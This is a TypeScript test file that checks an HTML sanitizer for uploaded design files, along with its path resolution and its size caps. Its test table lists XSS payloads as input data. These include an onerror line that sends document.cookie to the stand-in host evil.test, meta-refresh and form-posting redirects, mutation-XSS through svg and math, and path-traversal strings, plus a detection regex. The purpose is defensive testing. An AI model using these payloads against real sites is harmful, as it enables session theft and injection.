/**
 * WO-921 (ADR-013 D5): the sanitizer against hostile designs, one per vector of PRD-046 R6.10, and the
 * embedding of the design's own resources (D6).
 */
import { describe, expect, test } from 'vitest';
import { resolveDesignReference, sanitizeDesignHtml } from '../../src/design/sanitize.js';

const clean = (body: string, files: Record<string, string> = {}, head = '') =>
  sanitizeDesignHtml(`<!doctype html><html><head>${head}</head><body>${body}</body></html>`, 'index.html', new Map(Object.entries(files)));

/** Nothing that runs, navigates or asks the network for something. */
const FORBIDDEN = /<script|\son[a-z]+\s*=|javascript:|evil\.test|<meta|<base|<iframe|<object|<embed|<frame|<portal|formaction|\saction=|\sping=|srcset|srcdoc|<animate|<set|foreignobject|@import/i;

describe('sanitizeDesignHtml against hostile designs (WO-921)', () => {
  test.each([
    ['a script', '<script>fetch("/api/app/me")</script>'],
    ['a remote script', '<script src="https://evil.test/x.js"></script>'],
    ['a cookie reader', '<img src=x onerror="new Image().src=\'https://evil.test/?c=\'+document.cookie">'],
    ['an event handler', '<div ONCLICK="alert(1)" onpointerenter=alert(1)>x</div>'],
    ['a javascript: link', '<a href="javascript:alert(1)">x</a><a href="  JaVaScRiPt:alert(1)">y</a><a href="java&#9;script:alert(1)">z</a>'],
    ['a meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.test/">'],
    ['a base', '<base href="https://evil.test/">'],
    ['a frame', '<iframe srcdoc="<script>1</script>" src="https://evil.test/"></iframe><frameset><frame src="https://evil.test/"></frameset>'],
    ['plugins', '<object data="https://evil.test/a"></object><embed src="https://evil.test/a"><portal src="https://evil.test/"></portal>'],
    ['a form that posts out', '<form action="https://evil.test/" method=post><input formaction="https://evil.test/" type=submit></form>'],
    ['a ping', '<a href="#a" ping="https://evil.test/">x</a>'],
    ['resource hints', '<link rel="dns-prefetch" href="//evil.test"><link rel="preconnect" href="https://evil.test"><link rel=prefetch href="https://evil.test/a">'],
    ['a remote stylesheet', '<link rel="stylesheet" href="https://evil.test/a.css">'],
    ['remote images and media', '<img src="https://evil.test/a.png" srcset="https://evil.test/b.png 2x"><picture><source srcset="https://evil.test/c"></picture><video src="https://evil.test/v" poster="https://evil.test/p"></video><input type=image src="https://evil.test/i">'],
    ['css that fetches', '<style>@import "https://evil.test/a.css"; @import url(//evil.test/b); div{background:url( "https://evil.test/c" )}</style><div style="background-image:url(https://evil.test/d)">x</div>'],
    ['an svg that navigates', '<svg><a href="https://evil.test/"><text>x</text></a><a xlink:href="javascript:alert(1)">y</a><animate attributeName="href" values="javascript:alert(1)"/><set attributeName="href" to="https://evil.test/"/><use href="https://evil.test/i.svg#a"/><image href="https://evil.test/i"/><rect fill="url(https://evil.test/p)"/></svg>'],
    ['html smuggled through svg or math', '<svg><foreignObject><iframe src="https://evil.test/"></iframe></foreignObject><style><img src=x onerror=alert(1)></style></svg><math><mtext><table><mglyph><style><img src=x onerror=alert(1)>'],
    ['markup hidden from a scripting parser', '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript><template><script>1</script></template>'],
    ['markup hidden in comments', '<!--[if true]><script>alert(1)</script><![endif]--><!--!><script>x</script>-->'],
    ['a forged bridge link', '<a data-cn-href="https://evil.test/">x</a>'],
    ['a style that closes itself early', '<style>a::after{content:"</style><meta http-equiv=refresh content=0;url=https://evil.test/>"}</style>'],
  ])('neutralizes %s', (_name, body) => {
    const output = clean(body);

    expect(output).not.toMatch(FORBIDDEN);
    expect(sanitizeDesignHtml(output, 'index.html')).toBe(output);
  });

  test('keeps what a screen is made of', () => {
    const body =
      '<main class="a" id="m" data-cn-id="cn-1" aria-label="Inicio"><h1 style="color: red">Hola 👋</h1><form><label for="e">Correo</label><input id="e" type="email" placeholder="x" required=""></form>' +
      '<table><tbody><tr><td colspan="2">1</td></tr></tbody></table><svg viewBox="0 0 10 10"><defs><linearGradient id="g"><stop offset="0" stop-color="red"></stop></linearGradient></defs><path d="M0 0L1 1" fill="url(#g)"></path><use href="#g"></use></svg></main>';

    expect(clean(body)).toContain(body);
  });

  test('keeps the encoding and the viewport, and no other meta', () => {
    const head = '<meta charset="utf-8"><meta name="viewport" content="width=device-width">';
    expect(clean('', {}, head)).toContain(head);
    expect(clean('', {}, '<meta name="referrer" content="unsafe-url"><meta name="viewport" http-equiv="refresh" content="0">')).not.toContain('<meta');
  });

  test('links stay inside the design: fragments remain, screens are left for the bridge', () => {
    const output = clean('<a href="#s">1</a><a href="screens/two.html?x#y">2</a><a href="missing.html">3</a><a href="https://evil.test">4</a>', { 'screens/two.html': '' });

    expect(output).toContain('<a href="#s">1</a><a href="#" data-cn-href="screens/two.html">2</a><a href="#">3</a><a href="#">4</a>');
  });

  test('embeds the design’s stylesheets and vector images, sanitized like the rest', () => {
    const output = clean('<img src="img/logo.svg" alt="">', { 'css/site.css': 'b{background:url(https://evil.test/x)}</style><script>1</script>', 'img/logo.svg': '<svg/>' }, '<link rel="stylesheet" href="css/site.css">');

    expect(output).toContain('<style>b{background:url("")}<\\/style><script>1<\\/script></style>');
    expect(output).toContain(`<img src="data:image/svg+xml;base64,${Buffer.from('<svg/>').toString('base64')}" alt="">`);
    expect(output).not.toContain('<link');
  });

  test('keeps data: images and fragment paints', () => {
    expect(clean('<img src="data:image/png;base64,AA==">')).toContain('data:image/png;base64,AA==');
    expect(clean('<img src="data:text/html,<script>1</script>">')).toContain('<img>');
  });

  test.each([
    ['index.html', 'a.css', 'a.css'],
    ['screens/a.html', '../css/a.css', 'css/a.css'],
    ['screens/a.html', './b.html?q#f', 'screens/b.html'],
    ['index.html', '../x.html', null],
    ['index.html', '/x.html', null],
    ['index.html', '//evil.test/x.html', null],
    ['index.html', 'https://evil.test/x.html', null],
    ['index.html', 'a\\b.html', null],
    ['index.html', '%2e%2e/x.html', null],
    ['index.html', '', null],
  ])('from %s, "%s" is %s', (from, reference, expected) => {
    expect(resolveDesignReference(from, reference)).toBe(expected);
  });
});

describe('what the sanitizer embeds is bounded (SDD-159 C2)', () => {
  const MAX_OUTPUT = 6 * 1024 * 1024;
  const page = (body: string) => `<!doctype html><html><head></head><body>${body}</body></html>`;
  const run = (body: string, files: Record<string, string>) => {
    const started = performance.now();
    const out = sanitizeDesignHtml(page(body), 'index.html', new Map(Object.entries(files)));
    return { out, elapsed: performance.now() - started };
  };

  test('a stylesheet linked many times is embedded once', () => {
    const css = `b{color:red}${'/*x*/'.repeat(20_000)}`;

    const { out, elapsed } = run('<link rel="stylesheet" href="a.css">'.repeat(200), { 'a.css': css });

    expect(out.length).toBeLessThan(MAX_OUTPUT);
    expect(out.split('<style>')).toHaveLength(2);
    expect(elapsed).toBeLessThan(2_000);
  });

  test('an image repeated past the total cap makes the screen too complex', () => {
    const svg = `<svg><!--${'x'.repeat(200_000)}--></svg>`;

    const { out, elapsed } = run('<img src="a.svg">'.repeat(100), { 'a.svg': svg });

    expect(out.length).toBeLessThan(MAX_OUTPUT);
    expect(out).toContain('demasiado complejo');
    expect(elapsed).toBeLessThan(2_000);
  });

  test('many stylesheets that together pass the cap make it too complex, at any depth', () => {
    const files = Object.fromEntries(Array.from({ length: 10 }, (_, i) => [`${i}.css`, `b{}${' '.repeat(900_000)}`]));
    const links = Object.keys(files).map((path) => `<link rel="stylesheet" href="${path}">`).join('');

    const { out } = run(`<div><section>${links}</section></div>`, files);

    expect(out.length).toBeLessThan(MAX_OUTPUT);
    expect(out).toContain('demasiado complejo');
  });

  test('a repeated image under the cap is still embedded every time', () => {
    const { out } = run('<img src="a.svg"><img src="a.svg">', { 'a.svg': '<svg/>' });

    expect(out.match(/data:image\/svg\+xml;base64,/g)).toHaveLength(2);
  });
});
